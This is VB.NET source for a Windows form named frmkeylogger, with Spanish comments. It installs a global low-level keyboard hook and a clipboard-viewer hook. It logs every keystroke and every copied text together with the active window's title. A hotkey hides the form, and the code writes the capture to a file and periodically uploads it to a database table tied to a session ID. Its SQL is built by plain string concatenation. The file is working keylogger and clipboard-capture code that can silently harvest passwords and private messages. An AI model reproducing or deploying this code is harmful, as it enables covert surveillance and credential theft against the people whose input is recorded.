Imports System.Drawing
Imports System.Collections
Imports System.ComponentModel
Imports System.Windows.Forms
Imports System.Data
Imports System.Runtime.InteropServices
Imports System.IO

Public Class frmkeylogger

#Region "API Functions And Structures"

    'Event types
    Private Const WM_KEYUP As Integer = &H101
    Private Const WM_KEYDOWN As Short = &H100S
    Private Const WM_SYSKEYDOWN As Integer = &H104
    Private Const WM_SYSKEYUP As Integer = &H105
    Private _NAME_FILE As String = "\" & G_FILE_KEYLOGGER
    'Event Info structure
    Public Structure KBDLLHOOKSTRUCT
        Public vkCode As Integer 'KeyCode (Of interest to us)
        Public scanCode As Integer 'ScanCode
        Public flags As Integer
        Public time As Integer
        Public dwExtraInfo As Integer
    End Structure

    Enum virtualKey

        'Misc
        K_Return = Keys.Return
        K_Backspace = Keys.Back
        K_Space = Keys.Space
        K_Tab = Keys.Tab
        K_Esc = Keys.Escape

        K_Control = Keys.Control
        K_LControl = Keys.LControlKey
        K_RControl = Keys.RControlKey

        K_Delete = Keys.Delete
        K_End = Keys.End
        K_Home = Keys.Home
        K_Insert = Keys.Insert

        K_Shift = Keys.Shift
        K_LShift = Keys.LShiftKey
        K_RShift = Keys.RShiftKey

        K_Pause = Keys.Pause
        K_PrintScreen = Keys.PrintScreen

        K_LWin = Keys.LWin
        K_RWin = Keys.RWin

        K_Alt = Keys.Alt
        K_LAlt = Keys.Alt
        K_RAlt = Keys.Alt

        'Locks
        K_NumLock = Keys.NumLock
        K_CapsLock = Keys.CapsLock

        'Arrows
        K_Up = Keys.Up
        K_Down = Keys.Down
        K_Right = Keys.Right
        K_Left = Keys.Left

        'F1-24
        K_F1 = Keys.F1
        K_F2 = Keys.F2
        K_F3 = Keys.F3
        K_F4 = Keys.F4
        K_F5 = Keys.F5
        K_F6 = Keys.F6
        K_F7 = Keys.F7
        K_F8 = Keys.F8
        K_F9 = Keys.F9
        K_F10 = Keys.F10
        K_F11 = Keys.F11
        K_F12 = Keys.F12
        K_F13 = Keys.F13
        K_F14 = Keys.F14
        K_F15 = Keys.F15
        K_F16 = Keys.F16
        K_F17 = Keys.F17
        K_F18 = Keys.F18
        K_F19 = Keys.F19
        K_F20 = Keys.F20
        K_F21 = Keys.F21
        K_F22 = Keys.F22
        K_F23 = Keys.F23
        K_F24 = Keys.F24

        'Numpad
        K_Numpad0 = Keys.NumPad0
        K_Numpad1 = Keys.NumPad1
        K_Numpad2 = Keys.NumPad2
        K_Numpad3 = Keys.NumPad3
        K_Numpad4 = Keys.NumPad4
        K_Numpad5 = Keys.NumPad5
        K_Numpad6 = Keys.NumPad6
        K_Numpad7 = Keys.NumPad7
        K_Numpad8 = Keys.NumPad8
        K_Numpad9 = Keys.NumPad9

        'Math (numpad)
        K_Num_Add = Keys.Add
        K_Num_Divide = Keys.Divide
        K_Num_Multiply = Keys.Multiply
        K_Num_Subtract = Keys.Subtract
        K_Num_Decimal = Keys.Decimal

        'Caracteres e Números
        K_0 = Keys.D0
        K_1 = Keys.D1
        K_2 = Keys.D2
        K_3 = Keys.D3
        K_4 = Keys.D4
        K_5 = Keys.D5
        K_6 = Keys.D6
        K_7 = Keys.D7
        K_8 = Keys.D8
        K_9 = Keys.D9
        K_A = Keys.A
        K_B = Keys.B
        K_C = Keys.C
        K_D = Keys.D
        K_E = Keys.E
        K_F = Keys.F
        K_G = Keys.G
        K_H = Keys.H
        K_I = Keys.I
        K_J = Keys.J
        K_K = Keys.K
        K_L = Keys.L
        K_M = Keys.M
        K_N = Keys.N
        K_O = Keys.O
        K_P = Keys.P
        K_Q = Keys.Q
        K_R = Keys.R
        K_S = Keys.S
        K_T = Keys.T
        K_U = Keys.U
        K_V = Keys.V
        K_W = Keys.W
        K_X = Keys.X
        K_Y = Keys.Y
        K_Z = Keys.Z

        'Math (not numpad)
        K_Subtract = Keys.Subtract
        K_Decimal = Keys.Decimal

        'Mouse
        M_clic = 255

    End Enum

    'Keyboard hook related functions
    'Para 64 Bits los campos son Long
    'Private Declare Function UnhookWindowsHookEx Lib "user32" (ByVal hHook As Long) As Long
    'Private Declare Function SetWindowsHookEx Lib "user32" Alias "SetWindowsHookExA" (ByVal idHook As Long, ByVal lpfn As KeyboardHookDelegate, ByVal hmod As Long, ByVal dwThreadId As Long) As Long
    'Private Declare Function GetAsyncKeyState Lib "user32" (ByVal vKey As Long) As Long
    'Private Declare Function CallNextHookEx Lib "user32" (ByVal hHook As Long, ByVal nCode As Long, ByVal wParam As Long, ByVal lParam As KBDLLHOOKSTRUCT) As Long
    'Private Delegate Function KeyboardHookDelegate(ByVal Code As Long, ByVal wParam As Long, ByRef lParam As KBDLLHOOKSTRUCT) As Long

    'Para 32bits
    'Keyboard hook related functions
    Private Declare Function UnhookWindowsHookEx Lib "user32" (ByVal hHook As Long) As Long
    Private Declare Function SetWindowsHookEx Lib "user32" Alias "SetWindowsHookExA" (ByVal idHook As Long, ByVal lpfn As KeyboardHookDelegate, ByVal hmod As Long, ByVal dwThreadId As Long) As Long
    Private Declare Function GetAsyncKeyState Lib "user32" (ByVal vKey As Long) As Long
    Private Declare Function CallNextHookEx Lib "user32" (ByVal hHook As Long, ByVal nCode As Long, ByVal wParam As Long, ByVal lParam As KBDLLHOOKSTRUCT) As Long
    Private Delegate Function KeyboardHookDelegate(ByVal Code As Long, ByVal wParam As Long, ByRef lParam As KBDLLHOOKSTRUCT) As Long

    'Other API functions
    Private Declare Function GetForegroundWindow Lib "user32.dll" () As Int32
    Private Declare Function GetWindowText Lib "user32.dll" Alias "GetWindowTextA" (ByVal hwnd As Int32, ByVal lpString As String, ByVal cch As Int32) As Int32
#End Region


    Private KeyboardHandle As IntPtr = 0 'Handle of the hook
    Private LastCheckedForegroundTitle As String = "" 'Title of the foreground window when last checked
    Private callback As KeyboardHookDelegate = Nothing  'Delegate for the hook
    Private CurrentTitle As String = String.Empty
    Private _LineCurrent As Integer = 0

    Private KeyLog As String = String.Empty 'Variable which holds the text to be appended to the text file

    ''' <summary>
    ''' Gets the title of the active window
    ''' </summary>
    ''' <returns></returns>
    ''' <remarks></remarks>
    Private Function GetActiveWindowTitle() As String
        Dim MyStr As String
        MyStr = New String(Chr(0), 100)
        GetWindowText(GetForegroundWindow, MyStr, 100)
        MyStr = MyStr.Substring(0, InStr(MyStr, Chr(0)) - 1)

        Return MyStr
    End Function

    ''' <summary>
    ''' Checks if we set a hook or not
    ''' </summary>
    ''' <returns>True/False</returns>
    ''' <remarks></remarks>
    Private Function Hooked()
        Return KeyboardHandle <> 0 'If KeyboardHandle = 0 it means that it isn't hooked so return false, otherwise return true
    End Function

    ''' <summary>
    ''' Sets the keyboard hook
    ''' </summary>
    ''' <remarks></remarks>
    Public Sub HookKeyboard()
        Try
            callback = New KeyboardHookDelegate(AddressOf KeyboardCallback)
            KeyboardHandle = SetWindowsHookEx(13, callback, Process.GetCurrentProcess.MainModule.BaseAddress, 0)
        Catch ex As Exception
            dbSQL.Mensaje(ex)
        End Try
        'If KeyboardHandle <> 0 Then
        '    'Me.btnStop.Enabled = True
        '    'Me.btnStart.Enabled = False
        '    Label1.Text = "Active"
        '    Label1.ForeColor = Color.DarkGreen
        'End If
    End Sub

    ''' <summary>
    ''' Unsets the keyboard hook
    ''' </summary>
    ''' <remarks></remarks>
    Public Sub UnhookKeyboard()
        If (Hooked()) Then
            If UnhookWindowsHookEx(KeyboardHandle) <> 0 Then
                Label1.Text = "Not Active"
                Label1.ForeColor = Color.DarkRed
                KeyboardHandle = 0 'We have unhooked successfully
            End If
        End If
    End Sub

    ''' <summary>
    ''' Function to be called when there's a keyboard event
    ''' </summary>
    ''' <param name="Code">If this argument is lower than 0 you shouldn't block the event</param>
    ''' <param name="wParam">Type of event (Key UP/DOWN, etc.)</param>
    ''' <param name="lParam">Event Details</param>
    ''' <returns></returns>
    ''' <remarks></remarks>
    Public Function KeyboardCallback(ByVal Code As Int32, ByVal wParam As Int32, ByRef lParam As KBDLLHOOKSTRUCT) As Int32
        Try



            'Get current foreground window title
            CurrentTitle = GetActiveWindowTitle()

            'If title of the foreground window changed
            If CurrentTitle <> LastCheckedForegroundTitle Then
                LastCheckedForegroundTitle = CurrentTitle
                'Add a little header containing the application title and date
                'KeyLog &= vbCrLf & "----------- " & CurrentTitle & " (" & Now.ToString() & ") ------------" & vbCrLf
            End If

            'Variable to hold the text describing the key pressed
            Dim Key As String = ""

            'If event is KEYDOWN
            If wParam = WM_KEYDOWN Or wParam = WM_SYSKEYDOWN Then

                'If we can block events
                If Code >= 0 Then
                    'If Ctrl+Alt+S
                    If My.Computer.Keyboard.CtrlKeyDown And My.Computer.Keyboard.AltKeyDown And lParam.vkCode = virtualKey.K_S Then
                        Me.Visible = Not Me.Visible 'Hide/Show form
                        Return 1 'Block event
                    End If
                End If

                'Translate virtual key into character/expression
                Select Case lParam.vkCode
                    Case virtualKey.K_0 To virtualKey.K_9
                        Key = ChrW(lParam.vkCode)

                    Case virtualKey.K_Numpad0 To virtualKey.K_Numpad9
                        Key = ChrW(lParam.vkCode - 48)
                    Case virtualKey.K_A To virtualKey.K_Z
                        Key = ChrW(lParam.vkCode + 32)
                    Case virtualKey.K_Space
                        Key = "[space]"
                    Case virtualKey.K_RControl, virtualKey.K_LControl
                        Key = "[control]"
                    Case virtualKey.K_LAlt
                        Key = "[alt]"
                    Case virtualKey.K_RAlt
                        Key = "[alt gr]"
                    Case virtualKey.K_LShift, virtualKey.K_RShift
                        Key = "[shift]"
                    Case virtualKey.K_Return
                        Key = "[ENTER]"
                    Case virtualKey.K_Tab
                        Key = vbTab
                    Case virtualKey.K_Delete
                        Key = "[delete]"
                    Case virtualKey.K_Esc
                        Key = "[esc]"
                    Case virtualKey.K_CapsLock
                        If My.Computer.Keyboard.CapsLock Then
                            Key = "[/caps]"
                        Else
                            Key = "[caps]"
                        End If
                    Case virtualKey.K_F1 To virtualKey.K_F24
                        Key = "[F" & (lParam.vkCode - 111) & "]"
                    Case virtualKey.K_Right
                        Key = "[Right Arrow]"
                    Case virtualKey.K_Down
                        Key = "[Down Arrow]"
                    Case virtualKey.K_Left
                        Key = "[Left Arrow]"
                    Case virtualKey.K_Up
                        Key = "[Up Arrow]"
                    Case virtualKey.K_Backspace
                        Key = "[bkspace]"
                    Case virtualKey.K_Decimal, virtualKey.K_Num_Decimal
                        Key = "."
                    Case virtualKey.K_Subtract, virtualKey.K_Num_Subtract
                        Key = "-"
                    Case virtualKey.K_NumLock
                        Key = "[NumLock]"
                    Case Else
                        Key = lParam.vkCode 'If we didn't treat it, show the virtual key code (integer) so that we know what Case to add
                End Select

                'If event is Key UP
            ElseIf wParam = WM_KEYUP Or wParam = WM_SYSKEYUP Then
                Select Case lParam.vkCode
                    Case virtualKey.K_RControl, virtualKey.K_LControl
                        Key = "[/control]"
                    Case virtualKey.K_LAlt
                        Key = "[/alt]"
                    Case virtualKey.K_RAlt
                        Key = "[/alt gr]"
                    Case virtualKey.K_LShift, virtualKey.K_RShift
                        Key = "[/shift]"
                End Select

            End If

            'Add it to the log
            KeyLog &= Key
            'If Key <> "" Then
            '    Me.ListBox1.Items.Add(Key) 'Add it to the listbox for debugging purposes
            'End If

            Return CallNextHookEx(KeyboardHandle, Code, wParam, lParam) 'Let event go to the other applications
        Catch ex As Exception
            Return Nothing
            MsgBox(ex.Message)
        End Try
    End Function

    ''' <summary>
    ''' On tick
    ''' </summary>
    ''' <param name="sender"></param>
    ''' <param name="e"></param>
    ''' <remarks></remarks>
    Private Sub Timer1_Tick(ByVal sender As Object, ByVal e As System.EventArgs) Handles Timer1.Tick
        Try
            If G_SESSION_ID > 0 Then
                Dim _Cadena As String = String.Empty
                If Not CurrentTitle.Length > 0 Then
                    CurrentTitle = "Ventana No indentificada"
                End If
                '_Cadena &= String.Format("""{0}"", ""{1}"", ""{2}"", ""{3}""{4}", Date.Now.ToString("dd/MM/yyyy"), Date.Now.ToString("HH:mm:ss"), CurrentTitle, KeyLog.Replace(vbCr, "").Replace(vbLf, ""), vbCrLf)
                If KeyLog.Replace(vbCr, "").Replace(vbLf, "").Replace(" ", "_").Replace("'", "").Length > 0 Then
                    _Cadena &= String.Format("{0}, {1}, {2}, {3} {4}", Date.Now.ToString("dd/MM/yyyy"), Date.Now.ToString("HH:mm:ss"), CurrentTitle.Replace(" ", "_"), KeyLog.Replace(vbCr, "").Replace(vbLf, "").Replace(" ", "_").Replace("'", ""), vbCrLf)
                    My.Computer.FileSystem.WriteAllText(CurDir() & _NAME_FILE, _Cadena, True)
                    If chkMostrarkeylogger.Checked Then
                        txtMonitor.AppendText(_Cadena)
                    End If
                End If
                KeyLog = ""
                _Cadena = ""
                Timer1.Start()
            End If
        Catch ex As Exception
            Timer1.Start()
        End Try

    End Sub

    ''' <summary>
    ''' On Form Exit
    ''' </summary>
    ''' <param name="sender"></param>
    ''' <param name="e"></param>
    ''' <remarks></remarks>
    Private Sub frmkeylogger_FormClosing(ByVal sender As Object, ByVal e As System.Windows.Forms.FormClosingEventArgs) Handles Me.FormClosing
        Timer1.Stop()
        UnhookKeyboard()
        Dim _Cadena As String = String.Empty
        If Not CurrentTitle.Length > 0 Then
            CurrentTitle = "Ventana No indentificada"
        End If
        '_Cadena &= String.Format("""{0}"", ""{1}"", ""{2}"", ""{3}""{4}", Date.Now.ToString("dd/MM/yyyy"), Date.Now.ToString("HH:mm:ss"), CurrentTitle, KeyLog.Replace(vbCr, "").Replace(vbLf, ""), vbCrLf)
        If KeyLog.Replace(vbCr, "").Replace(vbLf, "").Replace(" ", "_").Replace("'", "").Length > 0 Then
            _Cadena &= String.Format("{0}, {1}, {2}, {3} {4}", Date.Now.ToString("dd/MM/yyyy"), Date.Now.ToString("HH:mm:ss"), CurrentTitle.Replace(" ", "_"), KeyLog.Replace(vbCr, "").Replace(vbLf, "").Replace(" ", "_").Replace("'", ""), vbCrLf)
            My.Computer.FileSystem.WriteAllText(CurDir() & _NAME_FILE, _Cadena, True)
            If chkMostrarkeylogger.Checked Then
                txtMonitor.AppendText(_Cadena)
            End If
        End If
        KeyLog = ""
        _Cadena = ""
        dbKeyLoger()
        My.Computer.FileSystem.WriteAllText(CurDir() & _NAME_FILE, "", False)
    End Sub

    Private Sub Form1_Load(sender As Object, e As EventArgs) Handles MyBase.Load
        My.Computer.FileSystem.WriteAllText(CurDir() & _NAME_FILE, "", False)
        Timer1.Start()
        HookKeyboard()
        tmDB.Start()
    End Sub

#Region "Monitor de Copi"
    <DllImport("User32.dll")> _
    Protected Shared Function SetClipboardViewer(hWndNewViewer As Integer) As Integer
    End Function

    <DllImport("User32.dll", CharSet:=CharSet.Auto)> _
    Public Shared Function ChangeClipboardChain(hWndRemove As IntPtr, hWndNewNext As IntPtr) As Boolean
    End Function

    <DllImport("user32.dll", CharSet:=CharSet.Auto)> _
    Public Shared Function SendMessage(hwnd As IntPtr, wMsg As Integer, wParam As IntPtr, lParam As IntPtr) As Long
    End Function


    Private nextClipboardViewer As IntPtr

    ''' <summary>
    ''' Required designer variable.
    ''' </summary>
    Private componentsCopy As System.ComponentModel.Container = Nothing

    Public Sub New()
        '
        ' Required for Windows Form Designer support
        '
        InitializeComponent()

        '
        ' TODO: Add any constructor code after InitializeComponent call
        '
        nextClipboardViewer = SetClipboardViewer(CInt(Me.Handle))
    End Sub


    'Protected Overrides Sub WndProc(ByRef m As System.Windows.Forms.Message)
    '    Try
    '        'defined in winuser.h
    '        Const WM_DRAWCLIPBOARD As Integer = &H308
    '        Const WM_CHANGECBCHAIN As Integer = &H30D

    '        Select Case m.Msg
    '            Case WM_DRAWCLIPBOARD
    '                DisplayClipboardData()
    '                SendMessage(nextClipboardViewer, m.Msg, m.WParam, m.LParam)
    '                Exit Select

    '            Case WM_CHANGECBCHAIN
    '                If m.WParam = nextClipboardViewer Then
    '                    nextClipboardViewer = m.LParam
    '                Else
    '                    SendMessage(nextClipboardViewer, m.Msg, m.WParam, m.LParam)
    '                End If
    '                Exit Select
    '            Case Else

    '                MyBase.WndProc(m)
    '                Exit Select
    '        End Select
    '    Catch ex As Exception
    '        MsgBox(ex.Message)
    '    End Try

    'End Sub

    Protected Overrides Sub WndProc(ByRef m As System.Windows.Forms.Message)
        Const WM_DRAWCLIPBOARD As Integer = &H308
        Const WM_CHANGECBCHAIN As Integer = &H30D

        Select Case m.Msg
            Case WM_DRAWCLIPBOARD
                DisplayClipboardData()
                SendMessage(nextClipboardViewer, m.Msg, m.WParam, m.LParam)
                Exit Sub

            Case WM_CHANGECBCHAIN
                If m.WParam = nextClipboardViewer Then
                    nextClipboardViewer = m.LParam
                Else
                    SendMessage(nextClipboardViewer, m.Msg, m.WParam, m.LParam)
                End If
                Exit Sub

            Case Else
                MyBase.WndProc(m)
                Exit Sub
        End Select
    End Sub

    Private Sub DisplayClipboardData()
        Try
            Dim iData As IDataObject = New DataObject()
            iData = Clipboard.GetDataObject()
            If iData.GetDataPresent(DataFormats.Rtf) Then
                KeyLog &= "[copia]" & DirectCast(iData.GetData(DataFormats.Text), String) & "[/copia]"
            ElseIf iData.GetDataPresent(DataFormats.Text) Then
                KeyLog &= "[copia]" & DirectCast(iData.GetData(DataFormats.Text), String) & "[/copia]"
            Else
                KeyLog &= "[copia]" & "[Clipboard data is not RTF or ASCII Text (Puede ser un archivo)]" & "[/copia]"
            End If
        Catch e As Exception
            MessageBox.Show(e.ToString())
        End Try
    End Sub
#End Region

    Private Sub tmDB_Tick(sender As Object, e As EventArgs) Handles tmDB.Tick
        Try
            dbKeyLoger()
            tmDB.Start()
        Catch ex As Exception
            tmDB.Start()
        End Try
    End Sub

    Private Sub dbKeyLoger()
        Try

            Dim _TotalNumberLine As Integer = 0
            Dim _Line As String
            Dim varCampos As String = String.Empty
            Dim varValores As String = String.Empty


            varCampos &= "pacc_id, "
            varCampos &= "keyl_key "
            If G_SESSION_ID > 0 Then

                _TotalNumberLine = GetNumberOfLines(CurDir() & _NAME_FILE)

                For x As Integer = _LineCurrent To _TotalNumberLine - 1
                    _Line = ReadALine(CurDir() & _NAME_FILE, _TotalNumberLine, x)

                    varValores &= String.Format("{0}, ", G_SESSION_ID)
                    varValores &= String.Format("'{0}' ", _Line)

                    dbSQL.fncSqlInsertDetalle("key_logger", varCampos, varValores, clSQL.opcion.no)

                    _Line = Nothing
                    varValores = String.Empty
                Next

                _LineCurrent = _TotalNumberLine

                dbSQL.transaccionInicia()
                dbSQL.fncInsertDetalle(clSQL.opcion.no)
                dbSQL.transaccionTermina()

            End If
        Catch ex As Exception
            dbSQL.transaccionCancela()
        End Try
    End Sub

    ''' <summary>
    ''' Funcion para leer una lina en especifico de un archivo
    ''' </summary>
    ''' <param name="File_Path"></param>
    ''' <param name="TotalLine"></param>
    ''' <param name="Line2Read"></param>
    ''' <returns></returns>
    ''' <remarks></remarks>
    Public Function ReadALine(ByVal File_Path As String, ByVal TotalLine As Integer, ByVal Line2Read As Integer) As String
        Dim Buffer As Array
        Dim Line As String
        If TotalLine <= Line2Read Then
            Return "No Such Line"
        End If
        Buffer = File.ReadAllLines(File_Path)
        Line = Buffer(Line2Read)
        Return Line
    End Function

    ''' <summary>
    ''' Metodo para obtener el numero de lineas
    ''' </summary>
    ''' <param name="file_path"></param>
    ''' <returns></returns>
    ''' <remarks></remarks>
    Public Function GetNumberOfLines(ByVal file_path As String) As Integer
        Dim sr As New StreamReader(file_path)
        Dim NumberOfLines As Integer
        Do While sr.Peek >= 0
            sr.ReadLine()
            NumberOfLines += 1
        Loop
        sr.Close()
        sr.Dispose()
        Return NumberOfLines
    End Function

End Class
